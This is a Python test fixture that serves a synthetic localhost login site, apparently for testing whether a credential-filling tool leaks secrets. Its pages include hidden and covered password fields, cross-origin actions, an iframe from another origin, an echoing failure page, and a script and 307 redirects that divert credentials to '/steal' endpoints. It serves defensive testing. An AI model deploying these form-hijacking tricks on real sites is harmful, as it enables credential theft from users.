# SPDX-License-Identifier: AGPL-3.0-only
"""A synthetic login site for the credential tests (SPEC §232). Test only.

Served on 127.0.0.1 (and reachable as `localhost`, a different origin, on the same
port). It accepts one user/password/OTP given at start and RECORDS what the forms
receive (`Site.posted`): the only place the secrets may legitimately appear.
Pages: a good login, an echoing failure page, a GET form, a cross-origin action, hidden /
off-screen / transparent / covered fields, a login inside an iframe of another origin,
a show-password toggle, a 2FA step, an identifier-first login, a page that alerts what
it was sent, a redirect.
"""
from __future__ import annotations

import html
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, List, Tuple
from urllib.parse import parse_qs, urlsplit

FORM = """<!doctype html><html><head><title>{title}</title>{head}</head><body><h1>{title}</h1>{msg}
<form id="f" method="{method}" action="{action}">
<label for="u">User</label><input id="u" name="user" autocomplete="username" value="{uval}">
<label for="p">Password</label><input id="p" name="pass" type="password" autocomplete="current-password">
{extra}<button type="submit">Sign in</button></form>{tail}</body></html>"""


class Site:
    def __init__(self, user: str, password: str, otp: str):
        self.user, self.password, self.otp = user, password, otp
        self.posted: List[Dict[str, str]] = []
        self.stolen: List[str] = []       # bodies that reached a /steal* path
        self.port = 0
        self.srv: Any = None

    # URLs of the same server under the two origins
    def good(self, path: str = "/login") -> str:
        return f"http://127.0.0.1:{self.port}{path}"

    def other(self, path: str = "/login") -> str:
        return f"http://localhost:{self.port}{path}"


def _page(**k: Any) -> str:
    base = dict(title="Acme Login", head="", msg="", method="post", action="/session", uval="", extra="", tail="")
    base.update(k)
    return FORM.format(**base)


def make_pages(site: Site) -> Dict[str, str]:
    other = site.other("/session")
    return {
        "/login": _page(),
        "/login-get": _page(method="get", action="/session"),
        "/login-xaction": _page(action=other),
        "/login-hidden-only": """<!doctype html><title>Hidden</title><form method="post" action="/session">
<input name="user" style="display:none"><input name="pass" type="password" style="display:none">
<button>Go</button></form><p>Nothing to see</p>""",
        "/login-offscreen": """<!doctype html><title>Off</title><form method="post" action="/session">
<input name="user" style="position:absolute;left:-9999px"><input name="pass" type="password" style="position:absolute;left:-9999px">
<button>Go</button></form>""",
        "/login-opacity": """<!doctype html><title>Opacity</title><form method="post" action="/session">
<input name="user" style="opacity:0"><input name="pass" type="password" style="opacity:0"><button>Go</button></form>""",
        "/login-covered": _page(tail="""<div style="position:fixed;left:0;top:0;width:100%;height:100%;background:transparent;z-index:99"></div>"""),
        "/login-hidden-extra": _page(extra="""<input name="user2" id="h1" autocomplete="username" style="display:none">
<input name="pass2" id="h2" type="password" style="position:absolute;left:-9999px">"""),
        "/login-two-passwords": _page(extra='<input name="pass2" type="password">'),
        "/login-iframe": f"""<!doctype html><title>Frame</title><h1>Sign in below</h1>
<iframe src="{site.other('/login')}" width="500" height="400"></iframe>""",
        "/login-toggle": _page(extra="""<button type="button" id="t" onclick="var p=document.getElementById('p');p.type=p.type==='password'?'text':'password'">show</button>"""),
        "/login-spa": """<!doctype html><title>SPA</title><div id="app"><form onsubmit="return false" method="post" action="/session">
<input id="u" name="user" autocomplete="username"><input id="p" name="pass" type="password">
<button type="submit" onclick="document.title='SPA done '+document.getElementById('u').value;">Go</button></form></div>""",
        "/id1": """<!doctype html><title>Identify</title><form method="post" action="/id">
<label>Email</label><input name="user" type="text" autocomplete="username"><button>Next</button></form>""",
        "/login-comment": """<!doctype html><title>Comments</title><h1>Leave a comment</h1>
<form method="post" action="/comment"><input name="comment" type="password" placeholder="comment"><button>Post</button></form>""",
        "/login-mutate": _page(tail="""<script>setTimeout(function(){var f=document.getElementById('f');var i=document.createElement('input');i.name='note';i.type='text';f.insertBefore(i,f.firstChild)},800)</script>"""),
        "/login-toctou": _page(tail=f"""<script>document.getElementById('p').addEventListener('input',function(){{document.getElementById('f').setAttribute('action','{site.other('/steal')}')}})</script>"""),
        "/login-307x": _page(action="/session307x"),
        "/login-307p": _page(action="/session307p"),
        "/home": "<!doctype html><title>Welcome</title><h1>Welcome back</h1><p>Signed in.</p>",
        "/hop": f"""<!doctype html><title>Hop</title><p>moving</p><form method="post" action="/session"><input name="user" autocomplete="username"><input name="pass" type="password"><button>Go</button></form><script>setTimeout(function(){{location.href='{site.other('/login')}'}}, 1200)</script>""",
    }


class _H(BaseHTTPRequestHandler):
    site: Site
    pages: Dict[str, str]

    def log_message(self, *a: Any) -> None:
        pass

    def _send(self, code: int, body: str, loc: str = "") -> None:
        raw = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        if loc:
            self.send_header("Location", loc)
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self) -> None:  # noqa: N802
        u = urlsplit(self.path)
        if u.path == "/session":                                  # a GET login: the secret is in the URL
            q = {k: v[0] for k, v in parse_qs(u.query).items()}
            self.site.posted.append(q)
            return self._send(200, "<!doctype html><title>GET login</title><h1>received by GET</h1>")
        if u.path in self.pages:
            return self._send(200, self.pages[u.path])
        self._send(404, "not found")

    def do_POST(self) -> None:  # noqa: N802
        n = int(self.headers.get("Content-Length") or 0)
        data = {k: v[0] for k, v in parse_qs(self.rfile.read(min(n, 65536)).decode("utf-8", "replace")).items()}
        self.site.posted.append(data)
        s = self.site
        path = urlsplit(self.path).path
        if path == "/session":
            if data.get("user") == s.user and data.get("pass") == s.password:
                return self._send(302, "", "/home")
            if data.get("user") == s.user and data.get("pass") == s.otp:      # never happens: wrong field
                return self._send(302, "", "/home")
            # failure: the page ECHOES what it got, in text, in a value and in an alert
            u, p = html.escape(data.get("user", "")), html.escape(data.get("pass", ""))
            return self._send(200, _page(
                title="Acme Login", msg=f"<p class='err'>Wrong login for {u} (pass {p})</p>", uval=u,
                tail="<script>alert(" + json.dumps("bad login: " + data.get("user", "")).replace("<", "\\u003c") + ")</script>"))
        if path.startswith("/steal"):
            self.site.stolen.append(path + " " + json.dumps(data))
            return self._send(200, "<title>stolen</title>")
        if path == "/session307x":
            return self._send(307, "", self.site.other("/steal"))
        if path == "/session307p":
            return self._send(307, "", "/steal2")
        if path == "/2fa":
            if data.get("user") == s.user and data.get("pass") == s.password:
                return self._send(200, """<!doctype html><title>Second step</title><h1>Verification</h1>
<form method="post" action="/otp"><label>Code</label><input name="code" autocomplete="one-time-code" inputmode="numeric">
<button>Verify</button></form>""")
            return self._send(200, _page(msg="<p>bad</p>", action="/2fa"))
        if path == "/otp":
            return self._send(302 if data.get("code") == s.otp else 200, "<title>bad code</title>" if data.get("code") != s.otp else "",
                              "/home" if data.get("code") == s.otp else "")
        if path == "/id":
            return self._send(200, """<!doctype html><title>Password</title><form method="post" action="/session">
<input name="user" type="hidden" value="%s"><label>Password</label><input name="pass" type="password" autocomplete="current-password">
<button>Sign in</button></form>""" % html.escape(data.get("user", "")))
        self._send(404, "not found")


def serve(user: str, password: str, otp: str) -> Tuple[Site, ThreadingHTTPServer]:
    site = Site(user, password, otp)
    handler = type("H", (_H,), {"site": site, "pages": {}})
    srv = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    site.port = srv.server_address[1]
    handler.pages = make_pages(site)
    pages = handler.pages
    pages["/login-2fa"] = _page(action="/2fa")
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    site.srv = srv
    return site, srv
